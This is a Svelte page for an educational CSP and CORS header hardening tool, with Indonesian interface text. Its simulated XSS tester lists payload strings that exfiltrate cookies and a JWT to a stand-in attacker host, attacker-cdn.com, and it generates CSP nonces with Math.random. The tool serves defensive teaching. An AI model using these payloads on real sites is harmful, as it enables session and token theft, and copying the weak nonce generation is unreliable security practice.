<script lang="ts">
	import { addToast } from '$lib/stores/toast.svelte';

	type ActiveTab = 'csp' | 'cors';

	let activeTab = $state<ActiveTab>('csp');

	// CSP State
	let defaultSrc = $state("'self'");
	let scriptSrc = $state("'self' 'nonce-dev404Secret'");
	let styleSrc = $state("'self' 'unsafe-inline'");
	let imgSrc = $state("'self' data: https:");
	let connectSrc = $state("'self' https://api.example.com");
	let frameAncestors = $state("'none'");
	let objectSrc = $state("'none'");
	let baseUri = $state("'self'");
	let upgradeInsecure = $state(true);

	// CORS State
	let corsAllowedOrigin = $state('https://app.client-trusted.com');
	let corsAllowCredentials = $state(true);
	let corsAllowMethods = $state('GET, POST, PUT, DELETE, OPTIONS');
	let corsAllowHeaders = $state('Content-Type, Authorization, X-Requested-With');
	let corsMaxAgeSec = $state(86400);

	// Exploit tests
	let testPayload = $state('<script src="https://attacker-cdn.com/exfiltrate.js"><\/script>');
	let exploitEvaluation = $state<{ blocked: boolean; reason: string } | null>(null);

	const toast = {
		success: (msg: string) => addToast(msg, 'success'),
		warning: (msg: string) => addToast(msg, 'warning'),
		error: (msg: string) => addToast(msg, 'error'),
		info: (msg: string) => addToast(msg, 'info'),
	};

	// Generate compiled CSP header
	let compiledCsp = $derived.by(() => {
		const directives: string[] = [];
		if (defaultSrc) directives.push(`default-src ${defaultSrc}`);
		if (scriptSrc) directives.push(`script-src ${scriptSrc}`);
		if (styleSrc) directives.push(`style-src ${styleSrc}`);
		if (imgSrc) directives.push(`img-src ${imgSrc}`);
		if (connectSrc) directives.push(`connect-src ${connectSrc}`);
		if (frameAncestors) directives.push(`frame-ancestors ${frameAncestors}`);
		if (objectSrc) directives.push(`object-src ${objectSrc}`);
		if (baseUri) directives.push(`base-uri ${baseUri}`);
		if (upgradeInsecure) directives.push('upgrade-insecure-requests');

		return directives.join('; ');
	});

	// Audit CSP security rating
	let cspSecurityScore = $derived.by(() => {
		let score = 100;
		if (scriptSrc.includes("'unsafe-inline'")) score -= 35;
		if (scriptSrc.includes("'unsafe-eval'")) score -= 25;
		if (objectSrc !== "'none'") score -= 15;
		if (frameAncestors === '*') score -= 20;
		if (defaultSrc === '*') score -= 25;
		return Math.max(0, score);
	});

	// Audit CORS configuration
	let corsVulnerabilities = $derived.by(() => {
		const issues: string[] = [];
		if (corsAllowedOrigin === '*' && corsAllowCredentials) {
			issues.push('CRITICAL: Access-Control-Allow-Origin "*" tidak boleh dipasangkan dengan Allow-Credentials "true" (RFC 7231 / Browser Rejection).');
		}
		if (corsAllowedOrigin === 'null') {
			issues.push('HIGH: Mengizinkan Origin "null" membuka celah sandboxed iframe exfiltration attack.');
		}
		if (corsAllowedOrigin === '*') {
			issues.push('MEDIUM: Wildcard "*" mengizinkan domain pihak ketiga mana pun membaca respon API publik.');
		}
		return issues;
	});

	function testXssExploit() {
		if (testPayload.includes('attacker-cdn.com')) {
			if (!scriptSrc.includes('attacker-cdn.com') && !scriptSrc.includes('*')) {
				exploitEvaluation = {
					blocked: true,
					reason: 'BLOCKED BY CSP! Sumber domain script attacker-cdn.com tidak diizinkan oleh script-src directive.',
				};
				toast.success('XSS Attack Berhasil Diblokir oleh CSP!');
			} else {
				exploitEvaluation = {
					blocked: false,
					reason: 'EXPLOIT BERHASIL TEMBUS! script-src mengizinkan wildcard * atau domain penyerang.',
				};
				toast.error('Celah Keamanan: Script berbahaya lolos dieksekusi!');
			}
		} else if (testPayload.includes('onerror') || testPayload.includes('eval')) {
			if (scriptSrc.includes("'unsafe-inline'") || scriptSrc.includes("'unsafe-eval'")) {
				exploitEvaluation = {
					blocked: false,
					reason: 'EXPLOIT BERHASIL! inline event handler / eval dieksekusi karena ada unsafe-inline / unsafe-eval.',
				};
				toast.error('XSS Inlined Lolos dieksekusi!');
			} else {
				exploitEvaluation = {
					blocked: true,
					reason: 'BLOCKED BY CSP! Inline execution diblokir karena tidak memiliki cryptographic nonce yang valid.',
				};
				toast.success('Inline XSS Berhasil Dicegah!');
			}
		} else {
			exploitEvaluation = {
				blocked: true,
				reason: 'BLOCKED BY CSP! Payload ditolak oleh default security policy.',
			};
			toast.info('Payload dinetralkan.');
		}
	}

	function generateNewNonce() {
		const rand = Math.random().toString(36).substring(2, 10);
		scriptSrc = `'self' 'nonce-${rand}'`;
		toast.info(`Cryptographic Nonce baru di-generate: nonce-${rand}`);
	}
</script>

<svelte:head>
	<title>CSP & CORS Preflight Security Hardener | NextWork</title>
</svelte:head>

<div class="sec-page">
	<div class="top-nav">
		<a href="/tools" class="btn-back">← Kembali ke Tools</a>
		<div class="brand-tag">🛡️ WEB APPLICATION SECURITY & HEADERS</div>
	</div>

	<header class="header">
		<div class="header-pre">OWASP TOP 10 · RFC 9110 & W3C CSP LEVEL 3</div>
		<h1 class="page-title">CSP & CORS Preflight Security Hardener</h1>
		<p class="page-subtitle">
			Rancang kebijakan <strong>Content Security Policy (CSP)</strong> anti-XSS, periksa kelemahan <code>unsafe-inline</code>, dan audit konfigurasi preflight <strong>CORS headers</strong>.
		</p>
	</header>

	<!-- Tab Switcher -->
	<div class="tabs-row">
		<button
			type="button"
			class="tab-btn"
			class:tab-active={activeTab === 'csp'}
			onclick={() => (activeTab = 'csp')}
		>
			1. Content Security Policy (Anti-XSS & Nonce)
		</button>
		<button
			type="button"
			class="tab-btn"
			class:tab-active={activeTab === 'cors'}
			onclick={() => (activeTab = 'cors')}
		>
			2. CORS Preflight & Credentials Audit
		</button>
	</div>

	{#if activeTab === 'csp'}
		<!-- CSP Section -->
		<div class="csp-layout">
			<!-- Left: Directives Form -->
			<div class="card">
				<div class="card-head">
					<h3 class="card-title">⚙️ CSP Directives Builder</h3>
					<button type="button" class="btn-nonce" onclick={generateNewNonce}>+ Roll New Nonce</button>
				</div>

				<div class="form-grid">
					<div class="f-group">
						<label for="def-src">default-src (Fallback Policy):</label>
						<input id="def-src" type="text" class="txt-in mono" bind:value={defaultSrc} />
					</div>

					<div class="f-group">
						<label for="script-src">script-src (JavaScript Execution Control):</label>
						<input id="script-src" type="text" class="txt-in mono" bind:value={scriptSrc} />
					</div>

					<div class="f-group">
						<label for="style-src">style-src (CSS Style Rules):</label>
						<input id="style-src" type="text" class="txt-in mono" bind:value={styleSrc} />
					</div>

					<div class="f-group">
						<label for="img-src">img-src (Images & Data URIs):</label>
						<input id="img-src" type="text" class="txt-in mono" bind:value={imgSrc} />
					</div>

					<div class="f-group">
						<label for="connect-src">connect-src (Fetch / XHR / WebSocket):</label>
						<input id="connect-src" type="text" class="txt-in mono" bind:value={connectSrc} />
					</div>

					<div class="f-group">
						<label for="frame-anc">frame-ancestors (Anti-Clickjacking / Iframe):</label>
						<input id="frame-anc" type="text" class="txt-in mono" bind:value={frameAncestors} />
					</div>

					<div class="f-group">
						<label for="obj-src">object-src (Flash / Applets):</label>
						<input id="obj-src" type="text" class="txt-in mono" bind:value={objectSrc} />
					</div>
				</div>

				<div class="compiled-box">
					<div class="c-title">HTTP Response Header String:</div>
					<pre class="c-pre mono">Content-Security-Policy: {compiledCsp}</pre>
				</div>
			</div>

			<!-- Right: Security Audit & XSS Exploit Sandbox -->
			<div class="card">
				<div class="score-banner">
					<div class="score-title">CSP Hardening Score</div>
					<div class="score-val mono" class:score-bad={cspSecurityScore < 70}>{cspSecurityScore}/100</div>
					<div class="score-sub">
						{#if cspSecurityScore >= 80}
							🟢 EXCELLENT: Bebas dari wildcard unsafe-inline dan injection umum.
						{:else if cspSecurityScore >= 60}
							🟡 MEDIUM: Mengandung celah inline styling / scripting yang bisa disalahgunakan.
						{:else}
							🔴 VULNERABLE: Berbahaya! XSS payload dapat dieksekusi dengan mudah.
						{/if}
					</div>
				</div>

				<div class="exploit-box">
					<h4 class="box-title">⚡ Interactive XSS Attack Simulator</h4>
					<div class="payload-select">
						<label for="pl-sel">Pilih Payload Uji Serangan:</label>
						<select
							id="pl-sel"
							class="sel-input"
							onchange={(e) => {
								testPayload = (e.target as HTMLSelectElement).value;
								exploitEvaluation = null;
							}}
						>
							<option value={'<script src="https://attacker-cdn.com/exfiltrate.js"><\/script>'}>
								1. External Script Injection (attacker-cdn.com)
							</option>
							<option value={'<img src="x" onerror="alert(document.cookie)">'}>
								2. Inline Event Handler Injection (onerror alert)
							</option>
							<option value={'eval("fetch(\'https://attacker-cdn.com?token=\' + localStorage.getItem(\'jwt\'))")'}>
								3. Dynamic Code Execution (eval exfiltration)
							</option>
						</select>
					</div>

					<div class="payload-preview mono">{testPayload}</div>

					<button type="button" class="btn-fire" onclick={testXssExploit}>
						🔥 Tembakkan Payload ke Browser Sandbox
					</button>

					{#if exploitEvaluation}
						<div
							class="res-eval"
							class:eval-pass={exploitEvaluation.blocked}
							class:eval-fail={!exploitEvaluation.blocked}
						>
							<div class="eval-stat">
								{exploitEvaluation.blocked ? '✓ BLOCKED BY BROWSER' : '✗ VULNERABILITY EXPLOITED'}
							</div>
							<div class="eval-reason">{exploitEvaluation.reason}</div>
						</div>
					{/if}
				</div>
			</div>
		</div>
	{:else}
		<!-- CORS Section -->
		<div class="cors-layout">
			<!-- Left: CORS Header Configurator -->
			<div class="card">
				<h3 class="card-title">⚙️ CORS Preflight Response Composer</h3>

				<div class="form-grid">
					<div class="f-group">
						<label for="cors-orig">Access-Control-Allow-Origin:</label>
						<input id="cors-orig" type="text" class="txt-in mono" bind:value={corsAllowedOrigin} />
						<div class="field-hint">Gunakan domain spesifik (bukan * jika membawa cookies/auth)</div>
					</div>

					<div class="f-group">
						<label class="toggle-lbl">
							<input type="checkbox" bind:checked={corsAllowCredentials} />
							<span><strong>Access-Control-Allow-Credentials: true</strong> (Cookies & Authorization headers)</span>
						</label>
					</div>

					<div class="f-group">
						<label for="cors-methods">Access-Control-Allow-Methods:</label>
						<input id="cors-methods" type="text" class="txt-in mono" bind:value={corsAllowMethods} />
					</div>

					<div class="f-group">
						<label for="cors-headers">Access-Control-Allow-Headers:</label>
						<input id="cors-headers" type="text" class="txt-in mono" bind:value={corsAllowHeaders} />
					</div>

					<div class="f-group">
						<label for="cors-age">Access-Control-Max-Age (Preflight Cache):</label>
						<input id="cors-age" type="number" class="txt-in mono" bind:value={corsMaxAgeSec} />
					</div>
				</div>

				<div class="compiled-box">
					<div class="c-title">Preflight HTTP 204 No Content Response:</div>
					<pre class="c-pre mono">HTTP/1.1 204 No Content
Access-Control-Allow-Origin: {corsAllowedOrigin}
Access-Control-Allow-Credentials: {corsAllowCredentials}
Access-Control-Allow-Methods: {corsAllowMethods}
Access-Control-Allow-Headers: {corsAllowHeaders}
Access-Control-Max-Age: {corsMaxAgeSec}</pre>
				</div>
			</div>

			<!-- Right: CORS Security Audit & Visual Flow -->
			<div class="card">
				<h3 class="card-title">🔍 CORS Vulnerability Audit</h3>

				{#if corsVulnerabilities.length > 0}
					<div class="cors-alert-box">
						{#each corsVulnerabilities as vuln}
							<div class="vuln-item">⚠️ {vuln}</div>
						{/each}
					</div>
				{:else}
					<div class="cors-pass-box">
						✓ Konfigurasi CORS aman! Tidak ditemukan kombinasi berbahaya wildcard dengan credentials.
					</div>
				{/if}

				<div class="preflight-flow">
					<div class="flow-title">Siklus Preflight OPTIONS Request:</div>
					<div class="flow-steps">
						<div class="step-card">
							<div class="s-num">1</div>
							<div class="s-text">Browser kirim <code>OPTIONS /api/data</code> dengan header <code>Origin</code> & <code>Access-Control-Request-Method</code>.</div>
						</div>
						<div class="step-card">
							<div class="s-num">2</div>
							<div class="s-text">Server verifikasi origin whitelist dan membalas <code>204 No Content</code> dengan daftar headers yang diizinkan.</div>
						</div>
						<div class="step-card">
							<div class="s-num">3</div>
							<div class="s-text">Jika lolos validasi, browser baru mengeksekusi request asli (<code>POST / PUT / DELETE</code>) bersama JWT cookies.</div>
						</div>
					</div>
				</div>
			</div>
		</div>
	{/if}
</div>

<style>
	.sec-page {
		max-width: 1240px;
		margin: 0 auto;
		padding: 2rem 1.5rem 5rem;
		font-family: 'Inter', system-ui, sans-serif;
		color: #1a202c;
	}

	.top-nav {
		display: flex;
		justify-content: space-between;
		align-items: center;
		margin-bottom: 1.5rem;
		border-bottom: 1px solid #ded8cc;
		padding-bottom: 0.85rem;
	}

	.btn-back {
		font-size: 0.85rem;
		font-weight: 600;
		color: #1e3a5f;
		text-decoration: none;
	}

	.brand-tag {
		font-size: 0.72rem;
		font-weight: 700;
		color: #1e3a5f;
		background: #f8f6f1;
		border: 1px solid #ded8cc;
		padding: 0.25rem 0.6rem;
		border-radius: 4px;
	}

	.header {
		margin-bottom: 1.5rem;
	}

	.header-pre {
		font-size: 0.72rem;
		font-weight: 700;
		color: #b8860b;
		letter-spacing: 1px;
		text-transform: uppercase;
		margin-bottom: 0.35rem;
	}

	.page-title {
		font-family: 'Source Serif 4', Georgia, serif;
		font-size: 2rem;
		color: #1e3a5f;
		margin: 0 0 0.5rem;
		font-weight: 700;
	}

	.page-subtitle {
		font-size: 0.95rem;
		color: #4a5568;
		line-height: 1.5;
		margin: 0;
	}

	.tabs-row {
		display: flex;
		gap: 0.5rem;
		margin-bottom: 1.5rem;
		border-bottom: 1px solid #ded8cc;
		padding-bottom: 0.5rem;
	}

	.tab-btn {
		background: none;
		border: none;
		padding: 0.55rem 1rem;
		font-size: 0.85rem;
		font-weight: 700;
		color: #718096;
		cursor: pointer;
		border-radius: 6px;
	}

	.tab-btn.tab-active {
		background: #1e3a5f;
		color: #ffffff;
	}

	.csp-layout, .cors-layout {
		display: grid;
		grid-template-columns: 1fr 1fr;
		gap: 1.5rem;
	}

	@media (max-width: 900px) {
		.csp-layout, .cors-layout {
			grid-template-columns: 1fr;
		}
	}

	.card {
		background: #ffffff;
		border: 1px solid #ded8cc;
		border-radius: 8px;
		padding: 1.25rem;
	}

	.card-head {
		display: flex;
		justify-content: space-between;
		align-items: center;
		margin-bottom: 1rem;
	}

	.card-title {
		font-size: 0.95rem;
		font-weight: 700;
		color: #1e3a5f;
		margin: 0;
	}

	.btn-nonce {
		background: #f8f6f1;
		border: 1px solid #ded8cc;
		border-radius: 4px;
		padding: 0.3rem 0.6rem;
		font-size: 0.72rem;
		font-weight: 700;
		color: #1e3a5f;
		cursor: pointer;
	}

	.form-grid {
		display: flex;
		flex-direction: column;
		gap: 0.75rem;
		margin-bottom: 1.25rem;
	}

	.f-group {
		display: flex;
		flex-direction: column;
		gap: 0.25rem;
	}

	.f-group label {
		font-size: 0.75rem;
		font-weight: 600;
		color: #4a5568;
	}

	.txt-in {
		padding: 0.45rem 0.65rem;
		font-size: 0.78rem;
		border: 1px solid #ded8cc;
		border-radius: 4px;
	}

	.field-hint {
		font-size: 0.68rem;
		color: #718096;
	}

	.toggle-lbl {
		display: flex;
		align-items: center;
		gap: 0.5rem;
		font-size: 0.75rem;
		cursor: pointer;
	}

	.compiled-box {
		background: #f8f6f1;
		border: 1px solid #ded8cc;
		border-radius: 6px;
		padding: 0.75rem;
	}

	.c-title {
		font-size: 0.72rem;
		font-weight: 700;
		color: #1e3a5f;
		margin-bottom: 0.35rem;
	}

	.c-pre {
		background: #ffffff;
		border: 1px solid #ded8cc;
		border-radius: 4px;
		padding: 0.5rem;
		font-size: 0.75rem;
		color: #1e3a5f;
		margin: 0;
		white-space: pre-wrap;
		word-break: break-all;
	}

	.score-banner {
		background: #f8f6f1;
		border: 1px solid #ded8cc;
		border-radius: 6px;
		padding: 1rem;
		text-align: center;
		margin-bottom: 1.5rem;
	}

	.score-title {
		font-size: 0.75rem;
		font-weight: 700;
		color: #718096;
		text-transform: uppercase;
	}

	.score-val {
		font-size: 2.2rem;
		font-weight: 800;
		color: #2d7a4f;
		margin: 0.25rem 0;
	}

	.score-bad { color: #a63d40; }

	.score-sub {
		font-size: 0.78rem;
		color: #4a5568;
	}

	.exploit-box {
		border-top: 1px solid #ded8cc;
		padding-top: 1rem;
	}

	.box-title {
		font-size: 0.85rem;
		font-weight: 700;
		color: #1e3a5f;
		margin: 0 0 0.85rem;
	}

	.payload-select {
		margin-bottom: 0.65rem;
		font-size: 0.75rem;
	}

	.sel-input {
		width: 100%;
		padding: 0.45rem;
		font-size: 0.78rem;
		border: 1px solid #ded8cc;
		border-radius: 4px;
		margin-top: 0.3rem;
	}

	.payload-preview {
		background: #f8f6f1;
		border: 1px solid #ded8cc;
		border-radius: 4px;
		padding: 0.5rem;
		font-size: 0.72rem;
		color: #a63d40;
		margin-bottom: 0.85rem;
		word-break: break-all;
	}

	.btn-fire {
		width: 100%;
		background: #1e3a5f;
		color: #ffffff;
		border: none;
		border-radius: 6px;
		padding: 0.6rem;
		font-size: 0.78rem;
		font-weight: 700;
		cursor: pointer;
		margin-bottom: 1rem;
	}

	.res-eval {
		border-radius: 6px;
		padding: 0.75rem;
		font-size: 0.75rem;
	}

	.eval-pass { background: #dcfce7; border: 1px solid #86efac; color: #166534; }
	.eval-fail { background: #fee2e2; border: 1px solid #fca5a5; color: #991b1b; }

	.eval-stat { font-weight: 800; margin-bottom: 0.2rem; }
	.eval-reason { line-height: 1.4; }

	.cors-alert-box {
		display: flex;
		flex-direction: column;
		gap: 0.5rem;
		background: #fee2e2;
		border: 1px solid #fca5a5;
		border-radius: 6px;
		padding: 0.85rem;
		margin-bottom: 1.5rem;
	}

	.vuln-item {
		font-size: 0.75rem;
		color: #991b1b;
		font-weight: 600;
		line-height: 1.4;
	}

	.cors-pass-box {
		background: #dcfce7;
		border: 1px solid #86efac;
		color: #166534;
		border-radius: 6px;
		padding: 0.85rem;
		font-size: 0.78rem;
		font-weight: 700;
		margin-bottom: 1.5rem;
	}

	.preflight-flow {
		border-top: 1px solid #ded8cc;
		padding-top: 1rem;
	}

	.flow-title {
		font-size: 0.78rem;
		font-weight: 700;
		color: #1e3a5f;
		margin-bottom: 0.65rem;
	}

	.flow-steps {
		display: flex;
		flex-direction: column;
		gap: 0.65rem;
	}

	.step-card {
		display: flex;
		align-items: flex-start;
		gap: 0.65rem;
		background: #f8f6f1;
		border: 1px solid #ded8cc;
		border-radius: 6px;
		padding: 0.65rem;
	}

	.s-num {
		width: 20px;
		height: 20px;
		border-radius: 50%;
		background: #1e3a5f;
		color: #ffffff;
		font-size: 0.72rem;
		font-weight: 800;
		display: flex;
		align-items: center;
		justify-content: center;
		flex-shrink: 0;
	}

	.s-text {
		font-size: 0.72rem;
		color: #4a5568;
		line-height: 1.4;
	}

	.mono { font-family: monospace; }
</style>
